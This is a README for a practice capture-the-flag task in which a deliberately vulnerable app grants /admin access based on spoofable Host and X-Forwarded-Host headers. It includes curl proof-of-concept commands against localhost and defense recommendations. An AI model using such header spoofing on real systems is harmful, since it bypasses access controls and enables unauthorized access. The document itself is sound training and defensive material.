# Task 3: Host Header Attacks (Classic Virtual Host Scenario)

Easy-Medium CTF-jeopardy task focused on Host Header trust issues.

## Goal

Exploit host-based routing logic to access the admin panel and retrieve the flag.

Flag format: `practice{...}`

## Vulnerability Summary

This application uses client-controlled host headers (`Host` and `X-Forwarded-Host`) as trusted input for admin access routing.

In `/admin`, the app checks whether the effective host equals `admin.challenge.local`.
If yes, it shows the flag. If not, access is denied.

Because the app trusts incoming headers directly, an attacker can spoof the host and bypass intended separation.

## Where the Vulnerability Is

- File: `app.py`
- Endpoint: `GET /admin`
- Vulnerable logic:
  - `get_effective_host()` prioritizes `X-Forwarded-Host`.
  - fallback to `Host`.
  - access is granted when observed host is `admin.challenge.local`.

## Hint Policy

Public hint content is intentionally kept minimal in this version.
Adjust or add explicit hints in templates/pages if you want a less guessy flow.

## Run

```bash
docker compose up --build
```

App URL:

- `http://localhost:7453`


## PoC Exploit

### Option A: spoof `Host`

```bash
curl -s -H 'Host: admin.challenge.local' http://localhost:7453/admin
```

### Option B: spoof `X-Forwarded-Host`

```bash
curl -s -H 'Host: challenge.local' -H 'X-Forwarded-Host: admin.challenge.local' http://localhost:7453/admin
```

Both return the admin page with `practice{...}`.

## Included Solver

```bash
./solve.sh
```

## Defense Recommendations

1. Do not use client-controlled host headers as an authorization control.
2. Enforce strict `server_name`/host allowlists at reverse proxy level.
3. Trust `X-Forwarded-*` only from known internal proxies.
4. Move access control to authenticated roles/sessions, not host-based checks.
5. Canonicalize and validate hostnames centrally before routing decisions.

## Notes

This challenge is intentionally vulnerable for training purposes.
